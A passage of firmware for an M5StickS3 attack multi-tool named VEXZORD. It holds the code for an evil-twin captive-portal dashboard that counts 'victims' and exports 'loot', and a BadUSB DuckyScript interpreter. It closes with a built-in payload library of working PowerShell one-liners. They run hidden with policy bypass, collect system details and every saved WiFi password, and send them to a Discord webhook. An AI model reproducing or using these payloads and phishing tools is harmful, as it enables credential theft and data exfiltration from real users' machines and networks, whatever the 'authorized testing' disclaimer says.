    // Horizontal scan line sweeps past the new letter
    for (int s = 0; s < 10; s++) {
      int sy = textY - 4 + s * 3;
      M5.Lcd.drawFastHLine(0, sy, 240, blendRGB565(C_ACCENT2, TFT_BLACK, 160 - s * 15));
      delay(6);
      M5.Lcd.drawFastHLine(0, sy, 240, TFT_BLACK);
    }
    // Redraw all revealed letters (scan line may have clipped them)
    M5.Lcd.setTextColor(C_EYE, TFT_BLACK);
    for (int j = 0; j <= i; j++) {
      char c2[2] = { NAME[j], 0 };
      M5.Lcd.drawString(c2, textX + j * charW, textY);
    }
    delay(60);
  }

  // Subtitle fades in
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(1);
  for (int a = 0; a <= 255; a += 25) {
    uint16_t c = blendRGB565(C_MUTED, TFT_BLACK, a);
    M5.Lcd.setTextColor(c, TFT_BLACK);
    M5.Lcd.drawString("multi-tool  //  m5stickS3", 120, 62);
    delay(20);
  }
  delay(300);

  // --- Phase 2: Blood drips from each letter (~1.5s) ---
  int dripX[NLEN]; int dripTarget[NLEN];
  for (int i = 0; i < NLEN; i++) {
    dripX[i] = textX + i * charW + charW / 2;
    dripTarget[i] = 30 + random(40);
  }
  unsigned long dStart = millis();
  static const float DRIP_NOTES[4] = {174.61f, 164.81f, 146.83f, 138.59f};  // F E D C#
  int dripNote = 0;
  while (millis() - dStart < 1500) {
    if (dripNote < 4 && millis() - dStart >= (unsigned long)dripNote * 340)
      bootNote(DRIP_NOTES[dripNote++], 330);     // descending line, ends before the laugh
    float t = (millis() - dStart) / 1500.0f;
    for (int i = 0; i < NLEN; i++) {
      float st = i * 0.08f;
      float p = (t - st) / (1.0f - st);
      if (p < 0) p = 0; if (p > 1) p = 1;
      drawBloodDrip(dripX[i], textY + 22, (int)(p * dripTarget[i]));
    }
    int pool = (int)(t * 20);
    if (pool > 0) fillVGrad(0, 135 - pool, 240, pool, C_BLOOD_DK, C_BLOOD);
    delay(25);
  }

  // --- Phase 3: Title opacity pulse + skull emerges with laugh (~2.5s) ---
  bool laughing = false;
  unsigned long laughT0 = 0;
  if (soundOn) {
    buildLaugh();
    if (laughBuf && laughLen) {
      laughT0 = millis();
      laughStartMs = laughT0;
      M5.Speaker.playRaw(laughBuf, laughLen, LAUGH_SR, false, 2, LAUGH_CH, false);
      laughing = true;
    }
  }

  const int bx = 40, by = 124, bw = 160, bh = 7;
  const int cx = 120, cyBase = 38;
  unsigned long p3Start = millis();
  const unsigned long P3DUR = 2500;
  int pulseDir = -1;
  int alpha = 255;

  while (millis() - p3Start < P3DUR) {
    unsigned long el = millis() - p3Start;
    float t = el / (float)P3DUR;
    // Jaw follows the laugh syllables when audio plays; otherwise a slow
    // idle chatter so the skull still feels alive with sound off.
    int jaw = laughing ? laughJawDrop(millis() - laughT0, 7)
                       : (int)(3.5f + 3.5f * sinf(el / 180.0f));
    bool open = jaw > 2;

    // Title fades out with pulsing opacity
    alpha += pulseDir * 12;
    if (alpha <= 40) { alpha = 40; pulseDir = 1; }
    if (alpha >= 255) { alpha = 255; pulseDir = -1; }

    M5.Lcd.fillRect(0, 0, 240, 110, TFT_BLACK);

    // Draw title with current alpha
    if (alpha > 20 && t < 0.7f) {
      uint16_t tc = blendRGB565(C_EYE, TFT_BLACK, alpha);
      M5.Lcd.setTextDatum(TL_DATUM);
      M5.Lcd.setTextSize(3);
      M5.Lcd.setTextColor(tc, TFT_BLACK);
      for (int j = 0; j < NLEN; j++) {
        char c2[2] = { NAME[j], 0 };
        M5.Lcd.drawString(c2, textX + j * charW, textY);
      }
    }

    // Skull rises from below (Y offset decreasing)
    int skullOff = (int)((1.0f - t) * 30);
    if (skullOff < 0) skullOff = 0;
    int bob = jaw > 4 ? 1 : 0;                    // head nods on each "ha"
    int sway = skullGaze(el, 2);                  // slight side-to-side sway
    drawSkullJaw(cx + sway, cyBase + bob + skullOff, jaw,
                 open ? C_EYE : C_EYEDIM, skullGaze(el, 3));

    // Eye tears
    int tearLen = (int)(el / 180);
    if (tearLen > 2) {
      int ey = cyBase + bob + skullOff + 2;
      drawBloodDrip(cx + sway - 17, ey + 11, min(tearLen, 36));
      drawBloodDrip(cx + sway + 17, ey + 11, min(tearLen, 36));
    }

    if (jaw > 4 && t > 0.15f) {
      M5.Lcd.setTextDatum(MC_DATUM);
      M5.Lcd.setTextSize(2);
      M5.Lcd.setTextColor(C_EYE, TFT_BLACK);
      M5.Lcd.drawString("HA HA HA!", 120, 101);
    }

    // Progress bar
    M5.Lcd.setTextDatum(MC_DATUM);
    M5.Lcd.setTextSize(1);
    M5.Lcd.setTextColor(C_MUTED, TFT_BLACK);
    M5.Lcd.drawString("VEXZORD  -  loading", 120, 114);
    M5.Lcd.drawRoundRect(bx, by, bw, bh, 3, C_MUTED);
    int w = (int)((long)(bw - 6) * el / P3DUR);
    if (w > bw - 6) w = bw - 6;
    M5.Lcd.fillRoundRect(bx + 3, by + 3, w, bh - 6, 2, C_ACCENT);

    delay(55);   // ~18 fps: jaw/gaze stay smooth and in sync
  }

  M5.Lcd.fillRoundRect(bx + 3, by + 3, bw - 6, bh - 6, 2, C_ACCENT);
  delay(150);

  bloodWash(1200);
  delay(200);
}

// -------- Reactive mascot (Pwnagotchi-style skull with moods) --------
// The boot skull lives on as a little creature on the dashboard: bored when no
// one is connected, hunting when clients join, and cackling on each capture.
// On the WPA-capture screen its eyes flare when a handshake lands.
Mood          mascotMood      = MOOD_BORED;   // current event mood (timed); enum Mood near top
unsigned long mascotMoodUntil = 0;            // event moods expire back to base
int           mascotShown     = -1;           // last drawn mood (to repick phrase)
int           mascotFrame     = 0;            // animation tick (blink / jaw)
String        mascotPhrase    = "";

// Fire a timed event mood (e.g. HAPPY for a few seconds after a capture).
void mascotEvent(Mood m, unsigned long ms) { mascotMood = m; mascotMoodUntil = millis() + ms; }

// Effective mood right now: a live event mood, else derived from the state.
Mood mascotEffectiveMood() {
  if (millis() < mascotMoodUntil) return mascotMood;
  int clients = portalStarted ? WiFi.softAPgetStationNum() : 0;
  // Hunting when clients are on the AP or the environment is busy enough
  // (same activity score the dashboard Skull Session card shows).
  return (clients > 0 || skullActivityScore() >= 35) ? MOOD_HUNTING : MOOD_BORED;
}

// A short taunt for the given mood (pt-br, kept <=14 chars to fit the card).
// Never repeats the previous phrase for the same mood.
const char* mascotPickPhrase(Mood m) {
  static const char* P[4][5] = {
    {"silencio...", "cade as almas", "fome sombria", "tumulo quieto", "zzz... nao"},
    {"farejando...", "vem, alma...", "cheiro de rede", "olhos abertos", nullptr},
    {"MUAHAHA!", "alma pega!", "mais uma alma", "que banquete", "delicia..."},
    {"HANDSHAKE!", "alma selada!", "MUAHAHAHA!", nullptr, nullptr}
  };
  static const int N[4] = {5, 4, 5, 3};
  static int lastIdx[4] = {-1, -1, -1, -1};
  int mi = (int)m;
  if (mi < 0 || mi > 3) mi = 0;
  int n = N[mi];
  int idx = (int)random(n);
  if (n > 1 && idx == lastIdx[mi]) idx = (idx + 1) % n;
  lastIdx[mi] = idx;
  return P[mi][idx];
}

// A compact shaded skull (~24px) for the mascot. `open` drops the jaw, `blink`
// closes the eyes, `eyeCol` tints the glow. Drawn over the card background.
void drawMascotSkullJaw(int cx, int cy, int jd, uint16_t eyeCol, bool blink, int gaze) {
  if (jd < 0) jd = 0; if (jd > 3) jd = 3;
  bool open = jd > 0;
  M5.Lcd.fillRoundRect(cx - 7, cy + 4 + jd, 14, 8, 3, C_BONE_SH);  // jaw shadow
  M5.Lcd.fillRoundRect(cx - 7, cy + 3 + jd, 14, 8, 3, C_BONE);     // jaw
  M5.Lcd.fillEllipse(cx, cy + 9 + jd, 5, 2, C_BONE);              // chin
  M5.Lcd.fillEllipse(cx + 1, cy,     12, 12, C_BONE_SH);           // cranium shadow
  M5.Lcd.fillEllipse(cx,     cy - 1, 12, 12, C_BONE);              // cranium
  M5.Lcd.fillEllipse(cx + 10, cy - 1, 2, 7, C_BONE_SH);            // temple shadow
  M5.Lcd.fillEllipse(cx, cy + 4, 9, 7, C_BONE);                    // tapered face
  M5.Lcd.fillEllipse(cx - 8, cy + 6, 3, 2, C_BONE_SH);             // cheek hollows
  M5.Lcd.fillEllipse(cx + 8, cy + 6, 3, 2, C_BONE_SH);
  M5.Lcd.fillEllipse(cx - 5, cy - 7, 4, 2, C_BONE_HI);             // forehead glint
  M5.Lcd.fillEllipse(cx - 4, cy - 6, 4, 2, C_BONE);
  const int ex = 5;
  for (int s = -1; s <= 1; s += 2) {
    M5.Lcd.fillEllipse(cx + s * ex, cy, 3, 4, C_SOCKET);           // socket pit
    M5.Lcd.fillTriangle(cx + s * 9, cy - 5, cx + s, cy - 2,
                        cx + s, cy - 6, C_BONE);                   // angry brow cut
    if (blink) {
      M5.Lcd.drawFastHLine(cx + s * ex - 2, cy, 5, eyeCol);        // closed eye
    } else {
      // Burning eye wandering slowly (gaze -2..+2, inside the socket).
      M5.Lcd.fillCircle(cx + s * ex + gaze, cy + 1, 2, eyeCol);
      M5.Lcd.drawPixel(cx + s * ex + gaze, cy + 1, C_SOCKET);      // pupil
    }
  }
  M5.Lcd.fillTriangle(cx - 2, cy + 3, cx + 2, cy + 3, cx, cy + 6, C_SOCKET);  // nose
  M5.Lcd.drawPixel(cx + 5, cy - 10, C_BONE_SH2);                   // crack
  M5.Lcd.drawPixel(cx + 6, cy - 9, C_BONE_SH2);
  M5.Lcd.drawPixel(cx + 7, cy - 9, C_BONE_SH2);
  M5.Lcd.fillRoundRect(cx - 6, cy + 7, 12, 3 + jd, 1, C_SOCKET);   // mouth cavity
  for (int i = 0; i < 4; i++)
    M5.Lcd.fillRect(cx - 6 + i * 3, cy + 7, 2, 2, C_BONE);         // upper teeth
  M5.Lcd.fillTriangle(cx - 3, cy + 8, cx - 1, cy + 8, cx - 2, cy + 10, C_BONE);  // fangs
  M5.Lcd.fillTriangle(cx + 1, cy + 8, cx + 3, cy + 8, cx + 2, cy + 10, C_BONE);
  if (open)
    for (int i = 0; i < 4; i++)
      M5.Lcd.fillRect(cx - 5 + i * 3, cy + 9 + jd, 2, 2, C_BONE_DIM);  // lower teeth
}

void drawMascotSkull(int cx, int cy, bool open, uint16_t eyeCol, bool blink) {
  drawMascotSkullJaw(cx, cy, open ? 3 : 0, eyeCol, blink, 0);
}

// Draw the mascot + mood phrase into the left of the victim card (on C_CARD).
void drawMascot() {
  Mood m = mascotEffectiveMood();
  if ((int)m != mascotShown) { mascotShown = m; mascotPhrase = mascotPickPhrase(m); mascotFrame = 0; }
  mascotFrame++;

  bool blink; int jaw = 0; uint16_t eyeCol; uint16_t pc;
  unsigned long laughEl = millis() - laughStartMs;
  bool laughing = laughStartMs && laughEl < (unsigned long)LAUGH_TOTAL_MS;
  switch (m) {
    case MOOD_HAPPY:
    case MOOD_THRILLED:
      // Jaw chatters in sync with the evil-laugh audio when it is playing.
      jaw = laughing ? laughJawDrop(laughEl, 3) : ((mascotFrame >> 1) & 1) * 3;
      blink = false; eyeCol = C_EYE; pc = C_COUNT; break;
    case MOOD_HUNTING:  blink = (mascotFrame % 24 == 0); eyeCol = C_EYE;    pc = C_ACCENT2; break;
    default:            blink = (mascotFrame % 18 == 0); eyeCol = C_EYEDIM; pc = C_MUTED;   break;
  }
  if (laughing && jaw == 0) jaw = laughJawDrop(laughEl, 3);

  M5.Lcd.fillRect(8, 99, 126, 30, C_PANEL);         // clear mascot + label + phrase area
  // Breathing bob: the skull rises/falls 1px on a slow 8-frame cycle so the
  // dashboard feels alive even when nothing is happening. Purely cosmetic,
  // stays inside the cleared card area (cy 113..115, skull radius 12).
  int bob = ((mascotFrame >> 3) & 1) ? 1 : -1;
  int sway = skullGaze(millis(), 1);
  drawMascotSkullJaw(26 + sway, 114 + bob, jaw, eyeCol, blink,
                     skullGaze(millis(), 2));
  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_ASH, C_PANEL);
  M5.Lcd.drawString("VICTIMS", 46, 104);
  M5.Lcd.setTextColor(pc, C_PANEL);
  M5.Lcd.drawString(mascotPhrase, 46, 117);
}

// Full dashboard repaint: header, SSID, gateway, and the victim-count card.
void drawMainScreen() {
  M5.Lcd.fillScreen(C_BG);

  uiHeaderBar("VEXZORD", true);
  drawStatusDot(true);

  // SSID
  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);
  M5.Lcd.drawString(twinActive ? ("SSID  >> EVIL TWIN ch" + String((int)twinChannel)) : "SSID", 8, 32);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG);
  String ssidShown = twinActive ? twinSSID : cfgSsid;
  if (ssidShown.length() > 18) ssidShown = ssidShown.substring(0, 17) + "~";
  M5.Lcd.drawString(ssidShown, 8, 42);

  // Battery gauge (top-right of the SSID row)
  drawBattery();

  // Access block: the IP + path to reach each thing (join the Wi-Fi first).
  String ip = APIP.toString();
  uiCard(4, 59, 232, 34, false);              // access panel
  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_ASH, C_PANEL);
  M5.Lcd.drawString("JOIN WI-FI, THEN OPEN:", 10, 62);
  // Portal (victim page) = any URL -> "/"
  M5.Lcd.setTextColor(C_ASH, C_PANEL);     M5.Lcd.drawString("Portal", 10, 73);
  M5.Lcd.setTextColor(C_ACCENT2, C_PANEL); M5.Lcd.drawString("http://" + ip + "/", 56, 73);
  // Admin dashboard = "/admin"
  M5.Lcd.setTextColor(C_ASH, C_PANEL);     M5.Lcd.drawString("Admin", 10, 83);
  M5.Lcd.setTextColor(C_ACCENT2, C_PANEL); M5.Lcd.drawString("http://" + ip + "/admin", 56, 83);

  // Victim-count card: reactive mascot (left) + the live count (right)
  uiCard(3, 96, 234, 36, false);
  M5.Lcd.setTextDatum(MR_DATUM);
  M5.Lcd.setTextSize(4);
  M5.Lcd.setTextColor(C_COUNT, C_PANEL);
  M5.Lcd.drawString(String(capcount), 232, 114);
  drawMascot();       // the little skull + its current mood

  drawBloodFrame();   // blood running down the screen
}

// On-screen QR for loot retrieval: scan with a phone (joined to the AP) to open
// the admin dashboard or pull the full capture export. The web server keeps
// serving underneath, so the scanned link actually loads.
void drawQRScreen(int page) {
  const char *url, *label, *path;
  if (page == 0) { url = "http://172.0.0.1/admin";      label = "Admin dashboard";   path = "/admin"; }
  else           { url = "http://172.0.0.1/export.csv"; label = "Loot export (CSV)"; path = "/export.csv"; }

  M5.Lcd.fillScreen(C_BG);
  fillVGrad(0, 0, 240, 26, C_HDR_TOP, C_HDR_BOT);
  M5.Lcd.setTextDatum(MC_DATUM);
  M5.Lcd.setTextSize(2);
  M5.Lcd.setTextColor(TFT_WHITE);
  M5.Lcd.drawString("LOOT - SCAN ME", 120, 13);

  // White quiet zone so phones lock on fast, then the QR itself.
  const int qs = 100, qx = 12, qy = 31;
  M5.Lcd.fillRect(qx - 5, qy - 5, qs + 10, qs + 10, TFT_WHITE);
  M5.Lcd.qrcode(url, qx, qy, qs, 4);

  int tx = 126;
  M5.Lcd.setTextDatum(TL_DATUM);
  M5.Lcd.setTextSize(1);
  M5.Lcd.setTextColor(C_MUTED, C_BG);   M5.Lcd.drawString("SCAN TO OPEN", tx, 33);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG); M5.Lcd.drawString(label, tx, 45);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG); M5.Lcd.drawString("172.0.0.1", tx, 62);
  M5.Lcd.setTextColor(C_ACCENT2, C_BG); M5.Lcd.drawString(path, tx, 73);
  M5.Lcd.setTextColor(C_MUTED, C_BG);   M5.Lcd.drawString("Join Wi-Fi first.", tx, 92);
  M5.Lcd.setTextColor(TFT_WHITE, C_BG); M5.Lcd.drawString("A: next", tx, 110);
  M5.Lcd.setTextColor(C_MUTED, C_BG);   M5.Lcd.drawString("hold B: exit", tx + 46, 110);
}

void applyBrightness() {
  M5.Display.setBrightness(BRIGHT_VALS[brightLevel]);
}

// Apply the stored speaker volume (0..100%) to the M5Unified speaker (0..255).
void applyVolume() {
  M5.Speaker.setVolume((uint8_t)map(spkVol, 0, 100, 0, 255));
  // Per-channel balance under the master volume: sub-harmony quietest,
  // menu clicks discreet, boot organ present, laugh at full.
  M5.Speaker.setChannelVolume(AMBIENT_CH, 55);   // soundtrack stays in the crypt walls
  M5.Speaker.setChannelVolume(HARM_CH, 90);
  M5.Speaker.setChannelVolume(BOOT_CH, 170);
  M5.Speaker.setChannelVolume(SFX_CH, 190);
  M5.Speaker.setChannelVolume(LAUGH_CH, 255);
}

// ======================= WiFi Duck (BadUSB) =======================
// A second project sharing this firmware: the M5StickS3 enumerates as a USB
// keyboard and "types" a DuckyScript payload into the host it is plugged into,
// triggered over Wi-Fi from the control panel. Inspired by the Dstike /
// SpaceHuhn WiFi Duck. For education / authorized testing only.

// When built without USB-OTG (DUCK_HID == 0) the KEY_* macros from
// USBHIDKeyboard.h are absent. Define them so the BLE Duck and duckKeyCode
// compile in both build configurations.
#if !DUCK_HID
  #ifndef KEY_LEFT_CTRL
    #define KEY_LEFT_CTRL   0x80
    #define KEY_LEFT_SHIFT  0x81
    #define KEY_LEFT_ALT    0x82
    #define KEY_LEFT_GUI    0x83
    #define KEY_UP_ARROW    0xDA
    #define KEY_DOWN_ARROW  0xD9
    #define KEY_LEFT_ARROW  0xD8
    #define KEY_RIGHT_ARROW 0xD7
    #define KEY_BACKSPACE   0xB2
    #define KEY_TAB         0xB3
    #define KEY_RETURN      0xB0
    #define KEY_ESC         0xB1
    #define KEY_INSERT      0xD1
    #define KEY_DELETE      0xD4
    #define KEY_PAGE_UP     0xD3
    #define KEY_PAGE_DOWN   0xD6
    #define KEY_HOME        0xD2
    #define KEY_END         0xD5
    #define KEY_CAPS_LOCK   0xC1
    #define KEY_F1          0xC2
  #endif
#endif

uint8_t duckKeyCode(const String &tok) {
  String k = tok; k.toUpperCase();
  if (k == "ENTER" || k == "RETURN")       return KEY_RETURN;
  if (k == "ESC"   || k == "ESCAPE")       return KEY_ESC;
  if (k == "TAB")                          return KEY_TAB;
  if (k == "SPACE")                        return ' ';
  if (k == "BACKSPACE" || k == "BKSP")     return KEY_BACKSPACE;
  if (k == "DELETE" || k == "DEL")         return KEY_DELETE;
  if (k == "INSERT" || k == "INS")         return KEY_INSERT;
  if (k == "HOME")                         return KEY_HOME;
  if (k == "END")                          return KEY_END;
  if (k == "PAGEUP"   || k == "PAGE_UP")   return KEY_PAGE_UP;
  if (k == "PAGEDOWN" || k == "PAGE_DOWN") return KEY_PAGE_DOWN;
  if (k == "UP"    || k == "UPARROW")      return KEY_UP_ARROW;
  if (k == "DOWN"  || k == "DOWNARROW")    return KEY_DOWN_ARROW;
  if (k == "LEFT"  || k == "LEFTARROW")    return KEY_LEFT_ARROW;
  if (k == "RIGHT" || k == "RIGHTARROW")   return KEY_RIGHT_ARROW;
  if (k == "CAPSLOCK")                     return KEY_CAPS_LOCK;
  if (k == "GUI" || k == "WINDOWS" || k == "WIN" || k == "META") return KEY_LEFT_GUI;
  if (k == "CTRL"  || k == "CONTROL")      return KEY_LEFT_CTRL;
  if (k == "ALT")                          return KEY_LEFT_ALT;
  if (k == "SHIFT")                        return KEY_LEFT_SHIFT;
  if (k.length() >= 2 && k[0] == 'F') {    // F1..F12
    int n = k.substring(1).toInt();
    if (n >= 1 && n <= 12) return (uint8_t)(KEY_F1 + (n - 1));
  }
  return 0;
}

// Press a whole line as a simultaneous combo (e.g. "CTRL ALT DELETE", "GUI r").
// Modifiers + named keys resolve through duckKeyCode(); a lone character is
// typed literally. All keys are released together afterwards.
void duckPressCombo(const String &line) {
  if (!duckBle) {
#if DUCK_HID
    int start = 0, np = 0;
    while (start < (int)line.length() && np < 8) {
      int sp = line.indexOf(' ', start);
      if (sp < 0) sp = line.length();
      String tok = line.substring(start, sp); tok.trim();
      start = sp + 1;
      if (tok.length() == 0) continue;
      uint8_t code = duckKeyCode(tok);
      if (code == 0 && tok.length() == 1) code = (uint8_t)tok[0];
      if (code) { DuckKbd.press(code); np++; }
    }
    delay(8);
    DuckKbd.releaseAll();
#endif
  } else {
    int start = 0;
    while (start < (int)line.length()) {
      int sp = line.indexOf(' ', start);
      if (sp < 0) sp = line.length();
      String tok = line.substring(start, sp); tok.trim();
      start = sp + 1;
      if (tok.length() == 0) continue;
      uint8_t code = duckKeyCode(tok);
      if (code == 0 && tok.length() == 1) code = (uint8_t)tok[0];
      if (code) bleKbdPress(code);
    }
    delay(8);
    bleKbdReleaseAll();
  }
}

// Store / update a DuckyScript variable or define (token includes its $ or #).
void duckSetVar(const String &name, const String &val) {
  for (int i = 0; i < duckVarCount; i++)
    if (duckVarName[i] == name) { duckVarVal[i] = val; return; }
  if (duckVarCount < DUCK_MAXVARS) {
    duckVarName[duckVarCount] = name;
    duckVarVal[duckVarCount]  = val;
    duckVarCount++;
  }
}

// Substitute every known $var / #define token in a string, longest names first
// so "$ab" isn't clobbered by an earlier "$a" replacement.
String duckExpand(String s) {
  if (duckVarCount == 0) return s;
  bool done[DUCK_MAXVARS] = { false };
  for (int n = 0; n < duckVarCount; n++) {       // pick the longest remaining name
    int pick = -1;
    for (int i = 0; i < duckVarCount; i++)
      if (!done[i] && (pick < 0 || duckVarName[i].length() > duckVarName[pick].length()))
        pick = i;
    if (pick < 0) break;
    done[pick] = true;
    if (duckVarName[pick].length()) s.replace(duckVarName[pick], duckVarVal[pick]);
  }
  return s;
}

// Execute one DuckyScript line. Only DELAY is non-blocking (it arms
// duckResumeAt); everything else runs inline because lines are short.
void duckRunLine(String line) {
  line.trim();
  if (line.length() == 0) return;

  int sp = line.indexOf(' ');
  String cmd  = (sp < 0) ? line : line.substring(0, sp);
  String rest = (sp < 0) ? ""   : line.substring(sp + 1);
  String CMD  = cmd; CMD.toUpperCase();

  if (CMD == "REM" || CMD.startsWith("//")) return;             // comment

  // DuckyScript 3.0-lite: constants (DEFINE #NAME value) and variables
  // (VAR $x = value). Both are textual substitutions applied to STRING/STRINGLN.
  if (CMD == "DEFINE") {
    int s2 = rest.indexOf(' ');
    if (s2 > 0) duckSetVar(rest.substring(0, s2), rest.substring(s2 + 1));
    return;
  }
  if (CMD == "VAR") {
    int eq = rest.indexOf('=');
    if (eq > 0) {
      String nm = rest.substring(0, eq); nm.trim();
      String vl = rest.substring(eq + 1); vl.trim();
      duckSetVar(nm, vl);
    }
    return;
  }

  if (CMD == "DELAY") {
    rest.trim();
    int dash = rest.indexOf('-');                               // "DELAY 200-800" = random
    long ms;
    if (dash > 0) {
      long lo = rest.substring(0, dash).toInt();
      long hi = rest.substring(dash + 1).toInt();
      ms = (hi > lo) ? random(lo, hi + 1) : lo;
    } else {
      ms = rest.toInt();
    }
    duckResumeAt = millis() + (unsigned long)ms;                // honored by duckTick()
    return;
  }
  if (CMD == "DEFAULTDELAY" || CMD == "DEFAULT_DELAY") {
    duckDefaultDelay = rest.toInt();
    return;
  }
  if (CMD == "REPEAT" || CMD == "REPLAY") {
    int n = rest.toInt();
    for (int i = 0; i < n; i++) duckRunLine(duckPrevLine);      // re-run last line
    return;                                                     // keep prevLine as-is
  }

  if (CMD == "STRING") {
    if (duckBle) {
      bleKbdPrint(duckExpand(rest));
    } else {
#if DUCK_HID
      DuckKbd.print(duckExpand(rest));
#endif
    }
  } else if (CMD == "STRINGLN") {
    if (duckBle) {
      bleKbdPrint(duckExpand(rest));
      bleKbdWrite(KEY_RETURN);
    } else {
#if DUCK_HID
      DuckKbd.print(duckExpand(rest));
      DuckKbd.write(KEY_RETURN);
#endif
    }
  } else {
    duckPressCombo(line);                                       // a key / combo
  }

  if (duckDefaultDelay > 0)                                     // gap between commands
    duckResumeAt = millis() + duckDefaultDelay;
  duckPrevLine = line;
}

// Advance the running script: wait out any DELAY, else run the next line. One
// line per call keeps the web server + buttons responsive while typing.
void duckTick() {
  if (!duckBusy) return;
  if (millis() < duckResumeAt) return;                          // still inside a DELAY
  if (duckLineStart >= (int)duckScript.length()) {              // reached the end
    duckBusy = false;
    duckStatusMsg = "Done (" + String(duckLinesDone) + " lines)";
    return;
  }
  int nl = duckScript.indexOf('\n', duckLineStart);
  if (nl < 0) nl = duckScript.length();
  String line = duckScript.substring(duckLineStart, nl);
  duckLineStart = nl + 1;
  line.replace("\r", "");
  if (line.length()) { duckRunLine(line); duckLinesDone++; }
}

// Load a script into the interpreter and start it from the top.
void duckStartScript(const String &script) {
  duckScript       = script;
  duckLineStart    = 0;
  duckResumeAt     = 0;
  duckDefaultDelay = 0;
  duckVarCount     = 0;        // fresh DEFINE/VAR table per run
  duckPrevLine     = "";
  duckLinesDone    = 0;
  duckLinesTotal   = 0;
  int p = 0;                                                    // count non-empty lines
  while (p < (int)script.length()) {
    int nl = script.indexOf('\n', p); if (nl < 0) nl = script.length();
    String l = script.substring(p, nl); l.trim();
    if (l.length()) duckLinesTotal++;
    p = nl + 1;
  }
  duckBusy = true;
  duckStatusMsg = "Running...";
}

void duckStop() {
  if (duckBle) {
    bleKbdReleaseAll();
  } else {
#if DUCK_HID
    DuckKbd.releaseAll();
#endif
  }
  duckBusy = false;
  duckStatusMsg = "Stopped";
}

// -------- Saved payloads on LittleFS --------

String duckReadFile(const String &path) {
  File f = LittleFS.open(path, FILE_READ);
  if (!f) return "";
  String s = f.readString();
  f.close();
  return s;
}

bool duckWriteFile(const String &path, const String &data) {
  LittleFS.mkdir(DUCK_DIR);
  File f = LittleFS.open(path, FILE_WRITE);
  if (!f) return false;
  f.print(data);
  f.close();
  return true;
}

// Turn a user-supplied payload name into a safe /duck/<name>.txt path
// (alnum/-/_ only, no path traversal).
String duckPathFor(String name) {
  String clean;
  for (size_t i = 0; i < name.length() && clean.length() < 24; i++) {
    char c = name[i];
    bool ok = (c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') ||
              (c >= 'A' && c <= 'Z') || c == '-' || c == '_';
    if (ok) clean += c;
  }
  if (clean.length() == 0) clean = "payload";
  return String(DUCK_DIR) + "/" + clean + ".txt";
}

// Stream the list of saved payload names as a JSON array.
void sendDuckList() {
  String out = "[";
  bool first = true;
  File dir = LittleFS.open(DUCK_DIR);
  if (dir && dir.isDirectory()) {
    for (File e = dir.openNextFile(); e; e = dir.openNextFile()) {
      String n = String(e.name());
      int slash = n.lastIndexOf('/'); if (slash >= 0) n = n.substring(slash + 1);
      if (n.endsWith(".txt")) {
        n = n.substring(0, n.length() - 4);
        out += (first ? "" : ",") + jsonStr(n);
        first = false;
      }
    }
  }
  out += "]";
  webServer.send(HTTP_CODE, "application/json", out);
}

// Load the saved payload names into the in-memory slot table (for on-device
// arming). Always keeps at least the implicit "payload" default.
void duckLoadSlots() {
  duckSlotCount = 0;
  File dir = LittleFS.open(DUCK_DIR);
  if (dir && dir.isDirectory()) {
    for (File e = dir.openNextFile(); e && duckSlotCount < DUCK_MAXSLOTS; e = dir.openNextFile()) {
      String n = String(e.name());
      int slash = n.lastIndexOf('/'); if (slash >= 0) n = n.substring(slash + 1);
      if (n.endsWith(".txt")) duckSlotName[duckSlotCount++] = n.substring(0, n.length() - 4);
    }
  }
  if (duckSlotCount == 0) duckSlotName[duckSlotCount++] = "payload";
  if (duckArmedSlot >= duckSlotCount) duckArmedSlot = 0;
}

// -------- Built-in payload library (the "ecosystem") --------
// One catalog entry as a JSON object: category / name / description / script.
static String libItem(const char *c, const char *n, const char *d, const char *s) {
  return String("{\"c\":") + jsonStr(c) + ",\"n\":" + jsonStr(n) +
         ",\"d\":" + jsonStr(d) + ",\"s\":" + jsonStr(s) + "}";
}

// Built-in payload library — JSON array. Categories: Recon (webhook exfil),
// Exfil, Access, Network, Windows, macOS, Linux, Text, Awareness, Examples,
// Funny. US keyboard layout. For authorized security testing only.
void sendDuckLibrary() {
  String o = "["; o.reserve(49152); bool f = true;
  #define LIB(c,n,d,s) do { o += (f ? "" : ","); o += libItem(c,n,d,s); f = false; } while (0)

  // ===== RECON — Discord webhook exfiltration =============================
  LIB("Recon", "Sysinfo -> Discord",
      "Hostname, user, IP, OS sent to Discord webhook. Set #WH.",
      "REM Sysinfo exfil to Discord\nDEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$h=$env:COMPUTERNAME;$u=$env:USERNAME;"
      "$ip=((ipconfig|sls 'IPv4')[0]-split':')[1].Trim();"
      "$os=(gcim Win32_OperatingSystem).Caption;"
      "$d='**'+$h+'**'+[char]10+'User: '+$u+[char]10+'IP: '+$ip+[char]10+'OS: '+$os;"
      "irm '#WH' -M Post -Body(@{content=$d}|ConvertTo-Json) -CT 'application/json'\"\n"
      "ENTER\n");
  LIB("Recon", "WiFi Passwords -> Discord",
      "Extracts all saved WiFi passwords and sends to Discord. Set #WH.",
      "REM WiFi password exfil\nDEFINE #WH https://discord.com/api/webhooks/CHANGE_ME\n"
      "DELAY 500\nGUI r\nDELAY 500\n"
      "STRING powershell -w h -ep bypass -c \""
      "$r=@();(netsh wlan show profiles)|sls ':\\s+(.+)$'|%{"
      "$n=$_.Matches[0].Groups[1].Value.Trim();"
      "$k=(netsh wlan show profile name=$n key=clear)|sls 'Key Content\\s+:\\s+(.+)$';"
      "$r+=$n+': '+$(if($k){$k.Matches[0].Groups[1].Value}else{'open'})};"
      "$d='WiFi '+$env:COMPUTERNAME+[char]10+($r-join[char]10);"
      "if($d.Length-gt1900){$d=$d.Substring(0,1900)};"
      "irm '#WH' -M Post -Body(@{content=$d}|ConvertTo-Json) -CT 'application/json'\"\n"
      "ENTER\n");
  LIB("Recon", "Network Info -> Discord",
